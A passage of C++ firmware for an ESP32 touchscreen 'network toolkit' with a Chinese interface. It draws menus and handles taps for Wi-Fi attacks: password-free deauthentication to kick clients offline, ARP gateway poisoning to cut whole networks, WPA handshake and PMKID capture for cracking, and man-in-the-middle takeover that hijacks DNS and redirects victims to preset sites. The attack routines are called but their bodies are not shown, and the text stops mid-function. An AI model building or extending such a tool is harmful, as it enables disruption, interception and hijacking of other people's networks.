static const char* authLabel(const ApInfo& a) {
  return (a.flags & APF_WPA3) ? "WPA3" : ((a.flags & APF_WPA2) ? "WPA2" : "OPEN");
}

static uint16_t authColor(const ApInfo& a) {
  if (a.flags & APF_WPA3) return C_ACC2;
  if (a.flags & APF_WPA2) return C_ACCENT;
  return C_MUTED;
}

// ------------------------------------------------------------------ CAL
static int  calStep = 0;
static int16_t calRx[4], calRy[4];
static bool calFail = false;
static int32_t calSumX = 0, calSumY = 0, calSamples = 0;
static uint32_t calDownAt = 0;

static void calTargets(int& x0, int& y0, int& x1, int& y1) { x0 = 12; y0 = 12; x1 = 227; y1 = 307; }

static void drawCal() {
  tft.fillScreen(C_BLACK);
  int x0, y0, x1, y1;
  calTargets(x0, y0, x1, y1);
  if (calValid) backChip(28);
  drawTextBold(20, 120, "触摸校准", C_TEXT);
  drawText(20, 148, "依次点击四角的圆点", C_MUTED);
  char stepTxt[24];
  snprintf(stepTxt, sizeof(stepTxt), "第 %d / 4 点", calStep + 1);
  drawText(20, 172, stepTxt, C_MUTED);
  if (calFail) drawText(20, 196, "失败，请重试", C_DANGER);
  int cx[4] = {x0, x1, x0, x1}, cy[4] = {y0, y0, y1, y1};
  for (int i = 0; i < 4; i++) {
    tft.drawCircle(cx[i], cy[i], 9, C_ACCENT);
    tft.drawCircle(cx[i], cy[i], 3, C_ACCENT);
  }
  tft.drawCircle(cx[calStep], cy[calStep], 13, C_DANGER);
}

static bool solve2(float a11, float a12, float b1, float a21, float a22, float b2, float& x, float& y) {
  float det = a11 * a22 - a12 * a21;
  if (fabsf(det) < 1e-6f) return false;
  x = (b1 * a22 - a12 * b2) / det;
  y = (a11 * b2 - b1 * a21) / det;
  return true;
}

static void finishCal() {
  int x0 = calRx[0], y0 = calRy[0];
  float dx1 = calRx[1] - x0, dy1 = calRy[1] - y0;
  float dx2 = calRx[2] - x0, dy2 = calRy[2] - y0;
  float a1, a2, b1, b2;
  if (!solve2(dx1, dy1, 219.0f, dx2, dy2, 0.0f, a1, a2)) { calFail = true; calStep = 0; drawCal(); return; }
  if (!solve2(dx1, dy1, 0.0f, dx2, dy2, 299.0f, b1, b2)) { calFail = true; calStep = 0; drawCal(); return; }
  kA1 = a1; kA2 = a2; kA3 = 12.0f - (a1 * x0 + a2 * y0);
  kB1 = b1; kB2 = b2; kB3 = 12.0f - (b1 * x0 + b2 * y0);
  float ex = kA1 * calRx[3] + kA2 * calRy[3] + kA3;
  float ey = kB1 * calRx[3] + kB2 * calRy[3] + kB3;
  if (fabsf(ex - 227) > 40 || fabsf(ey - 307) > 40) { calFail = true; calStep = 0; drawCal(); return; }
  calValid = true;
  prefs.putFloat("a1", kA1); prefs.putFloat("a2", kA2); prefs.putFloat("a3", kA3);
  prefs.putFloat("b1", kB1); prefs.putFloat("b2", kB2); prefs.putFloat("b3", kB3);
  prefs.putBool("cal", true);
  screen = SC_WELCOME;
}

// -------------------------------------------------------------- WELCOME
static void drawWelcome() {
  uint32_t t0 = millis();
  drawBg();
  TRACE(8);
  Serial.printf("[ui] wall %ums\n", (unsigned)(millis() - t0)); t0 = millis();
  scrimTop(150, 200);
  TRACE(9);
  Serial.printf("[ui] scrimT %ums\n", (unsigned)(millis() - t0)); t0 = millis();
  scrimBottom(130, 235);
  TRACE(10);
  Serial.printf("[ui] scrimB %ums\n", (unsigned)(millis() - t0)); t0 = millis();

  // wordmark, bottom-aligned on one baseline
  const char* mark = "CYD";
  int mw = bigWidth(mark, clockGlyphs, 9);
  drawBig((W - mw) / 2, 74, mark, C_WHITE, clockGlyphs, clockBits, CLOCKMaxH, 9);
  TRACE(11);
  Serial.printf("[ui] mark %ums\n", (unsigned)(millis() - t0)); t0 = millis();

  drawTracked((W - (textWidthOf("NETWORK TOOLKIT") - 8) - 13) / 2, 148, "NETWORK TOOLKIT",
              RGB565(150, 162, 184), 1);

  int hx = (W - 26) / 2;
  tft.drawFastHLine(hx, 176, 26, C_ACCENT);

  const char* hint = "进入系统";
  drawText((W - textWidthOf(hint)) / 2, 288, hint, RGB565(150, 158, 174));
  tft.drawFastHLine((W - 18) / 2, 308, 18, RGB565(60, 66, 82));
}

// ----------------------------------------------------------------- HOME
static void drawHome() {
  drawBg();
  scrimTop(110, 195);

  drawTracked(16, 8, "CYD TOOLKIT", C_DIM, 1);
  stateChip();

  drawTextBold(16, 40, "网络工具箱", C_TEXT);
  drawText(16, 62, "NETWORK TOOLKIT", C_DIM);

  card(12, 86, 216, 106, 18, C_CARD, 150, RGB565(36, 48, 70));
  tft.drawCircle(40, 128, 15, C_DANGER);
  tft.drawLine(31, 137, 49, 119, C_DANGER);
  drawTextBold(66, 112, "断网攻击", C_TEXT);
  drawText(66, 138, "断网 · 抓包 · 中间人", C_MUTED);
  drawText(206, 134, ">", C_ACCENT);

  card(12, 202, 104, 62, 14, C_CARD, 150, RGB565(32, 42, 62));
  drawText(26, 214, "扫描", C_TEXT);
  drawText(26, 236, "附近网络", C_DIM);

  card(124, 202, 104, 62, 14, C_CARD, 150, RGB565(32, 42, 62));
  drawText(138, 214, "状态", C_TEXT);
  char buf[24];
  snprintf(buf, sizeof(buf), "%d AP", apCount);
  drawText(138, 236, buf, C_DIM);

  card(12, 272, 104, 24, 12, C_CARD, 150, RGB565(32, 42, 62));
  drawText(22, 276, "开机密码", C_ACCENT);
  card(124, 272, 104, 24, 12, C_CARD, 150, RGB565(32, 42, 62));
  drawText(134, 276, "触摸校准", C_ACCENT);

  const char* foot = "ESP32-CYD · 240x320";
  drawText((W - textWidthOf(foot)) / 2, 302, foot, C_DIM);
}

// --------------------------------------------------------------- ATTACK
static void drawAttack() {
  drawBg();
  scrimTop(100, 195);
  backChip(28);
  drawTextBold(52, 32, "断网攻击", C_TEXT);
  drawText(52, 54, "选择一种方式", C_DIM);

  // 1) deauth, no password
  card(12, 66, 216, 56, 14, C_CARD, 155, RGB565(74, 34, 38));
  tft.drawCircle(33, 94, 9, C_DANGER);
  tft.drawLine(28, 99, 38, 89, C_DANGER);
  drawTextBold(52, 74, "免密码踢线", C_TEXT);
  drawText(52, 96, "2.4G断网", C_MUTED);
  drawText(206, 88, ">", C_ACCENT);

  // 2) ARP poison, needs password
  card(12, 128, 216, 56, 14, C_CARD, 155, RGB565(64, 46, 30));
  tft.drawCircle(33, 156, 9, C_ACC2);
  tft.drawLine(28, 161, 38, 151, C_ACC2);
  tft.drawLine(33, 156, 41, 156, C_ACC2);
  drawTextBold(52, 136, "网关毒化", C_TEXT);
  drawText(52, 158, "需密码 · 全网断网", C_MUTED);
  drawText(206, 150, ">", C_ACCENT);

  // 3) capture
  card(12, 190, 216, 56, 14, C_CARD, 155, RGB565(28, 42, 64));
  tft.drawRect(24, 212, 18, 14, C_ACCENT);
  tft.drawFastHLine(28, 216, 10, C_ACCENT);
  tft.drawFastHLine(28, 220, 7, C_ACCENT);
  drawTextBold(52, 198, "抓包破解", C_TEXT);
  drawText(52, 220, "免密码 · 存握手包", C_MUTED);
  drawText(206, 212, ">", C_ACCENT);

  // 4) MITM
  card(12, 252, 216, 56, 14, C_CARD, 155, RGB565(30, 52, 44));
  tft.drawRect(24, 274, 18, 14, C_ACC2);
  tft.drawFastHLine(28, 279, 10, C_ACC2);
  drawTextBold(52, 260, "中间人接管", C_TEXT);
  drawText(52, 282, "看请求 · 改网址", C_MUTED);
  drawText(206, 274, ">", C_ACCENT);
}

// --------------------------------------------------------------- APLIST
static void drawApList() {
  drawBg();
  scrimTop(100, 195);
  backChip(28);
  drawTextBold(52, 32, "选择目标", C_TEXT);
  char buf[24];
  snprintf(buf, sizeof(buf), "%d 个网络", apCount);
  drawText(52, 54, buf, C_DIM);

  for (int i = 0; i < 5; i++) {
    int idx = listTop + i;
    if (idx >= apCount) break;
    int y = 76 + i * 42;
    bool pmf = (aps[idx].flags & APF_WPA3) != 0;
    card(12, y, 216, 38, 11, C_CARD, 150, pmf ? RGB565(32, 62, 62) : RGB565(30, 40, 60));

    int lvl = aps[idx].rssi > -55 ? 4 : (aps[idx].rssi > -65 ? 3 : (aps[idx].rssi > -75 ? 2 : 1));
    for (int b = 0; b < 4; b++) {
      int bh = 3 + b * 3;
      tft.fillRect(22 + b * 4, y + 26 - bh, 3, bh, b < lvl ? authColor(aps[idx]) : RGB565(58, 66, 82));
    }

    drawTextLimit(44, y + 3, aps[idx].ssid, C_TEXT, 112);
    snprintf(buf, sizeof(buf), "CH%d  %ddBm", aps[idx].ch, aps[idx].rssi);
    drawText(44, y + 21, buf, C_DIM);

    const char* sec = authLabel(aps[idx]);
    int sw = textWidthOf(sec);
    drawText(216 - sw, y + 3, sec, authColor(aps[idx]));
    if (pmf) drawText(216 - sw - 32, y + 3, "PMF", C_ACC2);
  }

  card(12, 286, 216, 28, 14, C_CARD, 150, RGB565(32, 42, 62));
  drawText(24, 292, "重新扫描", C_ACCENT);
  drawText(186, 292, "更多 >", C_MUTED);
}

// ----------------------------------------------------------------- PASS
static const char* kbRows[5]      = {"1234567890", "qwertyuiop", "asdfghjkl", "zxcvbnm-_.", "/:;!?&+=~@"};
static const char* kbShiftRows[5] = {"!@#$%^&*()", "QWERTYUIOP", "ASDFGHJKL", "ZXCVBNM-_.", "/:;!?&+=~@"};
#define KB_X0   8
#define KB_Y0   116
#define KB_PITCH_W 23
#define KB_PITCH_H 25
#define KB_W    22
#define KB_H    23

static void drawPass() {
  drawBg();
  scrimTop(100, 195);
  backChip(28);
  drawTextBold(52, 32, "输入密码", C_TEXT);
  drawTextLimit(52, 54, gwSsid, C_DIM, 170);

  // plain text field (so the typed password is visible), long input shows its tail
  card(12, 78, 216, 34, 12, C_CARD, 170, RGB565(44, 58, 84));
  const int fieldW = 176;
  if (passBuf[0]) {
    const char* shown = passBuf;
    while (shown[0] && textWidthOf(shown) > fieldW) shown++;
    drawText(24, 86, shown, C_TEXT);
    if (((millis() / 500) & 1) && textWidthOf(shown) < fieldW)
      tft.fillRect(24 + textWidthOf(shown) + 2, 88, 2, 14, C_ACCENT);
  } else {
    drawText(24, 86, "输入 Wi-Fi 密码", C_DIM);
    if ((millis() / 500) & 1) tft.fillRect(24, 88, 2, 14, C_ACCENT);
  }

  for (int r = 0; r < 5; r++) {
    const char* row = passShift ? kbShiftRows[r] : kbRows[r];
    for (int c = 0; c < 10 && row[c]; c++) {
      int x = KB_X0 + c * KB_PITCH_W, y = KB_Y0 + r * KB_PITCH_H;
      card(x, y, KB_W, KB_H, 7, C_CARD, 165, RGB565(28, 36, 54));
      char ks[2] = { row[c], 0 };
      drawText(x + 7, y + 4, ks, C_TEXT);
    }
  }

  card(8, 243, 64, 24, 8, C_CARD, 165, RGB565(28, 36, 54));
  drawText(16, 247, "大写", passShift ? C_ACCENT : C_MUTED);
  card(76, 243, 100, 24, 8, C_CARD, 165, RGB565(28, 36, 54));
  drawText(108, 247, "空格", C_MUTED);
  card(180, 243, 52, 24, 8, C_CARD, 165, RGB565(28, 36, 54));
  drawText(194, 247, "<<", C_MUTED);

  card(12, 272, 216, 32, 16, C_ACCENT, 200, 0);
  const char* go = "连接";
  drawText((W - textWidthOf(go)) / 2, 280, go, C_WHITE);
}

// ------------------------------------------------------------------ LOCK
static void drawLock() {
  drawBg();
  scrimTop(100, 195);
  if (lockMode != 0) backChip(28);

  const char* title = "输入开机密码";
  const char* hint  = lockFails ? "密码错误" : "解锁后进入系统";
  const char* go    = "进入";
  if (lockMode == 1) { title = "设置开机密码"; hint = "首次开机 · 字母/数字/连字符"; go = "保存"; }
  else if (lockMode == 2) { title = "输入当前密码"; hint = "验证后可设置新密码"; go = "下一步"; }
  else if (lockMode == 3) { title = "设置新密码"; hint = "字母/数字/连字符 · 4 位以上"; go = "保存"; }

  drawTextBold(52, 32, title, C_TEXT);
  drawTextLimit(52, 54, hint, lockFails ? C_DANGER : C_DIM, 176);

  card(12, 78, 216, 34, 12, C_CARD, 170, RGB565(44, 58, 84));
  const int fieldW = 176;
  if (passBuf[0]) {
    const char* shown = passBuf;
    while (shown[0] && textWidthOf(shown) > fieldW) shown++;
    drawText(24, 86, shown, C_TEXT);
    if (((millis() / 500) & 1) && textWidthOf(shown) < fieldW)
      tft.fillRect(24 + textWidthOf(shown) + 2, 88, 2, 14, C_ACCENT);
  } else if (millis() < lockWaitUntil) {
    char wb[32];
    snprintf(wb, sizeof(wb), "错误过多 %d 秒", (int)((lockWaitUntil - millis()) / 1000) + 1);
    drawText(24, 86, wb, C_DANGER);
  } else {
    drawText(24, 86, (lockMode == 0) ? "输入开机密码" : "设置新密码", C_DIM);
    if ((millis() / 500) & 1) tft.fillRect(24, 88, 2, 14, C_ACCENT);
  }

  for (int r = 0; r < 5; r++) {
    const char* row = passShift ? kbShiftRows[r] : kbRows[r];
    for (int c = 0; c < 10 && row[c]; c++) {
      int x = KB_X0 + c * KB_PITCH_W, y = KB_Y0 + r * KB_PITCH_H;
      bool ok = lockCharOk(row[c]);
      card(x, y, KB_W, KB_H, 7, C_CARD, 165, RGB565(28, 36, 54));
      char ks[2] = { row[c], 0 };
      drawText(x + 7, y + 4, ks, ok ? C_TEXT : C_DIM);
    }
  }

  card(8, 243, 64, 24, 8, C_CARD, 165, RGB565(28, 36, 54));
  drawText(16, 247, "大写", passShift ? C_ACCENT : C_MUTED);
  card(76, 243, 100, 24, 8, C_CARD, 165, RGB565(28, 36, 54));
  drawText(110, 247, "清空", C_MUTED);
  card(180, 243, 52, 24, 8, C_CARD, 165, RGB565(28, 36, 54));
  drawText(194, 247, "<<", C_MUTED);

  card(12, 272, 216, 32, 16, C_ACCENT, 200, 0);
  drawText((W - textWidthOf(go)) / 2, 280, go, C_WHITE);
}

// ------------------------------------------------------------------ RUN
static void drawRun() {
  if (screen == SC_RUN3) {
    drawBg();
    scrimTop(100, 195);
    backChip(28);
    drawTextBold(52, 32, "中间人接管中", C_TEXT);
    char b3[52];
    card(12, 74, 216, 56, 14, C_CARD, 155, RGB565(30, 52, 44));
    drawTextLimit(24, 84, gwSsid, C_TEXT, 150);
    snprintf(b3, sizeof(b3), "%s · %d 台已接入", WiFi.softAPIP().toString().c_str(),
             (int)WiFi.softAPgetStationNum());
    drawText(24, 106, b3, C_DIM);
    tft.fillCircle(206, 88, 4, ((millis() / 400) & 1) ? C_ACC2 : RGB565(40, 66, 56));

    card(12, 138, 216, 66, 14, C_CARD, 150, RGB565(36, 48, 70));
    drawText(24, 146, "DNS 请求", C_DIM);
    snprintf(b3, sizeof(b3), "%lu", (unsigned long)mitDnsN);
    drawBig(24, 160, b3, C_TEXT, bigGlyphs, bigBits, BIGMaxH, 5);
    if (mitCount) drawTextLimit(150, 146, mitLogAt(0), C_ACC2, 66);
    drawText(150, 164, mitRedirect ? "劫持中" : "转发中", mitRedirect ? C_DANGER : C_ACC2);
    drawText(150, 182, mitRedirect ? "点此关闭" : "点此开启", C_DIM);

    card(12, 212, 104, 58, 12, C_CARD, 150, RGB565(32, 42, 62));
    drawText(22, 220, "转发", C_DIM);
    snprintf(b3, sizeof(b3), "%lu", (unsigned long)relFwd);
    drawBig(22, 232, b3, C_MUTED, bigGlyphs, bigBits, BIGMaxH, 3);

    card(124, 212, 104, 58, 12, C_CARD, 150, RGB565(32, 42, 62));
    drawText(134, 220, "回程", C_DIM);
    snprintf(b3, sizeof(b3), "%lu", (unsigned long)relBack);
    drawBig(134, 232, b3, C_MUTED, bigGlyphs, bigBits, BIGMaxH, 3);

    drawTextLimit(12, 274, mitRedirect ? mitTarget : "转发模式 · 不改网址", C_MUTED, 216);

    card(12, 288, 216, 30, 15, C_DANGER, 165, 0);
    const char* st3 = "停止";
    drawText((W - textWidthOf(st3)) / 2, 295, st3, C_WHITE);
    return;
  }
  if (screen == SC_RUN1 && apnActive) {          // ARP poison view
    drawBg();
    scrimTop(100, 195);
    backChip(28);
    drawTextBold(52, 32, "网关毒化中", C_TEXT);
    char jb[48];
    card(12, 74, 216, 58, 14, C_CARD, 155, RGB565(38, 50, 72));
    drawTextLimit(24, 84, deauthTarget.ssid[0] ? deauthTarget.ssid : gwSsid, C_TEXT, 150);
    snprintf(jb, sizeof(jb), "CH %d   网关 %u.%u.%u.%u", (int)WiFi.channel(),
             (unsigned)B0(apnGwIp), (unsigned)B1(apnGwIp), (unsigned)B2(apnGwIp), (unsigned)B3(apnGwIp));
    drawText(24, 106, jb, C_DIM);
    tft.fillCircle(206, 88, 4, ((millis() / 300) & 1) ? C_DANGER : RGB565(86, 40, 44));

    card(12, 142, 216, 70, 14, C_CARD, 150, RGB565(36, 48, 70));
    drawText(24, 152, "毒化帧", C_DIM);
    snprintf(jb, sizeof(jb), "%lu", (unsigned long)apnSent);
    drawBig(24, 170, jb, C_TEXT, bigGlyphs, bigBits, BIGMaxH, 6);

    card(12, 220, 104, 58, 12, C_CARD, 150, RGB565(32, 42, 62));
    drawText(22, 228, "失败", C_DIM);
    snprintf(jb, sizeof(jb), "%lu", (unsigned long)apnBad);
    drawBig(22, 240, jb, C_MUTED, bigGlyphs, bigBits, BIGMaxH, 3);

    card(124, 220, 104, 58, 12, C_CARD, 150, RGB565(32, 42, 62));
    drawText(134, 228, "信号", C_DIM);
    snprintf(jb, sizeof(jb), "%d", (int)WiFi.RSSI());
    drawBig(134, 240, jb, C_MUTED, bigGlyphs, bigBits, BIGMaxH, 3);

    card(12, 288, 216, 30, 15, C_DANGER, 165, 0);
    const char* stp = "停止";
    drawText((W - textWidthOf(stp)) / 2, 295, stp, C_WHITE);
    return;
  }
  if (screen == SC_RUN1) {
    drawBg();
    scrimTop(100, 195);
    backChip(28);
    drawTextBold(52, 32, "全网络断线中", C_TEXT);
    char jb[48];
    card(12, 74, 216, 58, 14, C_CARD, 155, RGB565(38, 50, 72));
    drawTextLimit(24, 84, deauthTarget.ssid, C_TEXT, 150);
    snprintf(jb, sizeof(jb), "CH %d   免密码踢线", (int)deauthTarget.ch);
    drawText(24, 106, jb, C_DIM);
    tft.fillCircle(206, 88, 4, ((millis() / 300) & 1) ? C_DANGER : RGB565(86, 40, 44));

    card(12, 142, 216, 70, 14, C_CARD, 150, RGB565(36, 48, 70));
    drawText(24, 152, "踢下线帧", C_DIM);
    snprintf(jb, sizeof(jb), "%lu", (unsigned long)deauthSent);
    drawBig(24, 170, jb, C_TEXT, bigGlyphs, bigBits, BIGMaxH, 6);

    card(12, 220, 104, 58, 12, C_CARD, 150, RGB565(32, 42, 62));
    drawText(22, 228, "客户端", C_DIM);
    snprintf(jb, sizeof(jb), "%d", clientCount);
    drawBig(22, 240, jb, C_MUTED, bigGlyphs, bigBits, BIGMaxH, 3);

    card(124, 220, 104, 58, 12, C_CARD, 150, RGB565(32, 42, 62));
    drawText(134, 228, "状态", C_DIM);
    drawTextBold(134, 244, deauthActive ? "运行中" : "已停止", deauthActive ? C_DANGER : C_DIM);

    card(12, 288, 216, 30, 15, C_DANGER, 165, 0);
    const char* st2 = "停止";
    drawText((W - textWidthOf(st2)) / 2, 295, st2, C_WHITE);
    return;
  }
  // SC_RUN2 - handshake capture (drawn by the fall-through below)  audit:draw SC_RUN2
  drawBg();
  scrimTop(100, 195);
  backChip(28);
  drawTextBold(52, 32, "抓包进行中", C_TEXT);
  char cb[56];
  card(12, 74, 216, 58, 14, C_CARD, 155, RGB565(52, 44, 30));
  drawTextLimit(24, 84, capSsid[0] ? capSsid : "(未选择)", C_TEXT, 150);
  snprintf(cb, sizeof(cb), "CH %d   %s", (int)capCh, capActive ? "监听中" : "已停止");
  drawText(24, 106, cb, C_DIM);
  tft.fillCircle(206, 88, 4, capActive ? C_ACC2 : RGB565(52, 60, 70));

  card(12, 142, 216, 70, 14, C_CARD, 150, RGB565(36, 48, 70));
  drawText(24, 152, "EAPOL 帧", C_DIM);
  snprintf(cb, sizeof(cb), "%lu", (unsigned long)capEapol);
  drawBig(24, 170, cb, C_TEXT, bigGlyphs, bigBits, BIGMaxH, 6);

  card(12, 220, 104, 58, 12, C_CARD, 150, RGB565(32, 42, 62));
  drawText(22, 228, "握手", C_DIM);
  snprintf(cb, sizeof(cb), "%lu", (unsigned long)capHandshake);
  drawBig(22, 240, cb, C_MUTED, bigGlyphs, bigBits, BIGMaxH, 3);

  card(124, 220, 104, 58, 12, C_CARD, 150, RGB565(32, 42, 62));
  drawText(134, 228, "PMKID", C_DIM);
  snprintf(cb, sizeof(cb), "%lu", (unsigned long)capPmkid);
  drawBig(134, 240, cb, C_MUTED, bigGlyphs, bigBits, BIGMaxH, 3);

  card(12, 288, 216, 30, 15, C_DANGER, 165, 0);
  const char* stc = "停止";
  drawText((W - textWidthOf(stc)) / 2, 295, stc, C_WHITE);
}

// ------------------------------------------------------------- WALLPAPER
static void drawBusy(const char* msg) {
  drawBg();
  scrimTop(100, 195);
  card(24, 132, 192, 56, 14, C_CARD, 160, RGB565(38, 50, 72));
  drawText((W - textWidthOf(msg)) / 2, 152, msg, C_TEXT);
}


// ---------------------------------------------------------------- SITES
static void drawSites() {
  drawBg();
  scrimTop(100, 195);
  backChip(28);
  drawTextBold(52, 32, "重定向到", C_TEXT);
  char b[24];
  snprintf(b, sizeof(b), "%d 个预设", siteCount);
  drawText(52, 54, b, C_DIM);
  if (!siteCount) {
    drawText(20, 300, "未找到 cyd/sites.jsonl", C_DIM);
  }
  int y = 74;
  for (int i = 0; i < 4; i++) {
    int idx = listTop + i;
    if (idx >= siteCount) break;
    bool sel = (idx == siteSel);
    card(12, y, 216, 40, 11, sel ? C_ACCENT : C_CARD, sel ? 150 : 145,
         sel ? C_ACCENT : RGB565(32, 42, 62));
    drawTextLimit(24, y + 4, siteName[idx], sel ? C_WHITE : C_TEXT, 190);
    drawTextLimit(24, y + 22, siteUrl[idx], C_DIM, 190);
    y += 46;
  }
  card(12, 272, 216, 30, 15, C_ACCENT, 175, 0);
  const char* go = "下一步";
  drawText((W - textWidthOf(go)) / 2, 279, go, C_WHITE);
}

// ================================================================ input
static bool ptIn(int x, int y, int rx, int ry, int rw, int rh) {
  return x >= rx && x < rx + rw && y >= ry && y < ry + rh;
}

static void handleTap(int x, int y) {
  switch (screen) {
    case SC_WELCOME:
      passBuf[0] = 0; passShift = false; lockFails = 0;
      lockMode = lockHas ? 0 : 1;
      screen = SC_LOCK; drawLock(); break;

    case SC_HOME:
      if (ptIn(x, y, 12, 86, 216, 106)) { screen = SC_ATTACK; drawAttack(); }
      else if (ptIn(x, y, 12, 202, 104, 62)) { wifiScanAps(); drawHome(); toast("扫描完成"); }
      else if (ptIn(x, y, 124, 202, 104, 62)) { drawHome(); toast("就绪"); }
      else if (ptIn(x, y, 12, 270, 104, 24)) {
        passBuf[0] = 0; passShift = false; lockFails = 0;
        lockMode = lockHas ? 2 : 1;
        screen = SC_LOCK; drawLock();
      }
      else if (ptIn(x, y, 124, 270, 104, 24)) {
        calStep = 0; calFail = false; calSamples = 0;
        screen = SC_CAL; drawCal();
      }
      break;

    case SC_ATTACK:
      if (ptIn(x, y, 8, 28, 34, 26)) { screen = SC_HOME; drawHome(); }
      else if (ptIn(x, y, 12, 66, 216, 56)) {
        atkMode = 0; attackIsDeauth = true;          // deauth, no password
        wifiScanAps(); listTop = 0; screen = SC_APLIST; drawApList();
      } else if (ptIn(x, y, 12, 128, 216, 56)) {
        atkMode = 3; attackIsDeauth = false;         // ARP poison, needs password
        wifiScanAps(); listTop = 0; screen = SC_APLIST; drawApList();
      } else if (ptIn(x, y, 12, 190, 216, 56)) {
        atkMode = 1; attackIsDeauth = false;         // capture
        wifiScanAps(); listTop = 0; screen = SC_APLIST; drawApList();
      } else if (ptIn(x, y, 12, 252, 216, 56)) {
        atkMode = 2; attackIsDeauth = false;         // MITM
        loadSites(); listTop = 0; siteSel = 0;
        screen = SC_SITES; drawSites();
      }
      break;

    case SC_APLIST: {
      if (ptIn(x, y, 8, 28, 34, 26)) { screen = SC_ATTACK; drawAttack(); break; }
      if (ptIn(x, y, 12, 286, 216, 28)) { wifiScanAps(); listTop = 0; drawApList(); break; }
      if (ptIn(x, y, 168, 286, 60, 28)) {
        listTop = (listTop + 5) % (apCount > 5 ? apCount - 4 : 1);
        drawApList(); break;
      }
      for (int i = 0; i < 5; i++) {
        int idx = listTop + i;
        if (idx >= apCount) break;
        if (ptIn(x, y, 12, 76 + i * 42, 216, 38)) {
          const ApInfo& tap = aps[idx];
          bool openNet = !(tap.flags & (APF_WPA2 | APF_WPA3));
          char saved[65];
          passApIdx = idx;
          if (atkMode == 0) {                 // real deauth: no password needed
            snprintf(gwSsid, sizeof(gwSsid), "%s", tap.ssid);
            deauthStart(tap);
            screen = SC_RUN1; drawRun();
            break;
          }
          if (atkMode == 1) {
            snprintf(gwSsid, sizeof(gwSsid), "%s", tap.ssid);
            capStart(tap);
            screen = SC_RUN2; drawRun();
            break;
          }
          if (openNet || passLoad(tap.ssid, saved, sizeof(saved))) {
            snprintf(gwSsid, sizeof(gwSsid), "%s", tap.ssid);
            drawBusy(openNet ? "开放网络，正在连接" : "使用已保存密码");
            bool ok;
            if (atkMode == 3) {
              ok = apnStart(tap, openNet ? "" : saved);
              if (ok) { screen = SC_RUN1; drawRun(); } else { toast("连接失败"); drawApList(); }
            } else if (atkMode == 2) {
              ok = mitStart(tap, openNet ? "" : saved);
              if (ok) { screen = SC_RUN3; drawRun(); } else { toast("连接失败"); drawApList(); }
            }
          } else {
            snprintf(gwSsid, sizeof(gwSsid), "%s", tap.ssid);
            passBuf[0] = 0; passShift = false;
            screen = SC_PASS; drawPass();
          }
          break;
        }
      }
      break;
    }

    case SC_PASS: {
      if (ptIn(x, y, 8, 28, 34, 26)) { screen = SC_APLIST; drawApList(); break; }
      int n = (int)strlen(passBuf);
      if (ptIn(x, y, 8, 243, 64, 24)) { passShift = !passShift; drawPass(); break; }
      if (ptIn(x, y, 76, 243, 100, 24)) { if (n < 60) { passBuf[n++] = ' '; passBuf[n] = 0; drawPass(); } break; }
      if (ptIn(x, y, 180, 243, 52, 24)) { if (n > 0) passBuf[n - 1] = 0; drawPass(); break; }
      if (ptIn(x, y, 12, 272, 216, 32)) {
        if (atkMode == 3) {
          if (apnStart(aps[passApIdx], passBuf)) { screen = SC_RUN1; drawRun(); }
          else { toast("连接失败"); drawPass(); }
        } else if (atkMode == 2) {
          if (mitStart(aps[passApIdx], passBuf)) { screen = SC_RUN3; drawRun(); }
          else { toast("连接失败"); drawPass(); }
        }
        break;
      }
      for (int r = 0; r < 5; r++) {
        const char* row = passShift ? kbShiftRows[r] : kbRows[r];
        for (int c = 0; c < 10 && row[c]; c++) {
          if (ptIn(x, y, KB_X0 + c * KB_PITCH_W, KB_Y0 + r * KB_PITCH_H, KB_W, KB_H)) {
            if (n < 60) { passBuf[n++] = row[c]; passBuf[n] = 0; }
            drawPass();
            break;
          }
        }
      }
      break;
    }

    case SC_LOCK: {
      if (millis() < lockWaitUntil) break;
      int n = (int)strlen(passBuf);
      if (lockMode != 0 && ptIn(x, y, 8, 28, 34, 26)) { screen = SC_HOME; drawHome(); break; }
      if (ptIn(x, y, 8, 243, 64, 24)) { passShift = !passShift; drawLock(); break; }
      if (ptIn(x, y, 76, 243, 100, 24)) { passBuf[0] = 0; drawLock(); break; }
      if (ptIn(x, y, 180, 243, 52, 24)) { if (n > 0) passBuf[n - 1] = 0; drawLock(); break; }
      if (ptIn(x, y, 12, 272, 216, 32)) {          // confirm
        if (lockMode == 0) {
          if (lockCheck(passBuf)) {
            lockFails = 0; passBuf[0] = 0;
            screen = SC_HOME; drawHome(); toast("已解锁");
          } else {
            if (++lockFails >= 5) { lockWaitUntil = millis() + 15000; lockFails = 0; }
            passBuf[0] = 0; drawLock(); toast("密码错误");
          }
        } else if (lockMode == 2) {
          if (lockCheck(passBuf)) { passBuf[0] = 0; lockMode = 3; drawLock(); }
          else {
            if (++lockFails >= 5) { lockWaitUntil = millis() + 15000; lockFails = 0; }
            passBuf[0] = 0; drawLock(); toast("密码错误");
          }
        } else {                                    // first set / set new
          if (n < LOCK_MIN_LEN) { toast("至少 4 位"); break; }
          lockStore(passBuf);
          lockFails = 0; passBuf[0] = 0;
          screen = SC_HOME; drawHome(); toast(lockMode == 3 ? "密码已更新" : "密码已设置");
        }
        break;
      }
      for (int r = 0; r < 5; r++) {
        const char* row = passShift ? kbShiftRows[r] : kbRows[r];
        for (int c = 0; c < 10 && row[c]; c++) {
          if (ptIn(x, y, KB_X0 + c * KB_PITCH_W, KB_Y0 + r * KB_PITCH_H, KB_W, KB_H)) {
            if (lockCharOk(row[c])) { if (n < 60) { passBuf[n++] = row[c]; passBuf[n] = 0; } }
            else toast("只支持字母/数字/-");
            drawLock();
            break;
          }
        }
      }
      break;
    }

    case SC_SITES: {
      if (ptIn(x, y, 8, 28, 34, 26)) { screen = SC_ATTACK; drawAttack(); break; }
      if (ptIn(x, y, 12, 272, 216, 30)) {
        wifiScanAps(); listTop = 0; screen = SC_APLIST; drawApList(); break;
      }
      for (int i = 0; i < 4; i++) {
        int idx = listTop + i;
        if (idx >= siteCount) break;
        if (ptIn(x, y, 12, 74 + i * 46, 216, 40)) {
          siteSel = idx;
          mitRedirect = true;
          snprintf(mitTarget, sizeof(mitTarget), "%s", siteUrl[idx]);
          toast("已选重定向目标");
          drawSites();
          break;
        }
      }
      break;
    }

    case SC_RUN1:
    case SC_RUN2:
      if (ptIn(x, y, 8, 28, 34, 26) || ptIn(x, y, 12, 288, 216, 30)) {
        apnStop(); capStop(); deauthStop(); radioJamStop(); floodStop(); mitStop();
        screen = SC_ATTACK; drawAttack();
      }
      break;

    case SC_RUN3:
      if (ptIn(x, y, 8, 28, 34, 26) || ptIn(x, y, 12, 288, 216, 30)) {
        apnStop(); capStop(); deauthStop(); radioJamStop(); floodStop(); mitStop();
        screen = SC_ATTACK; drawAttack();
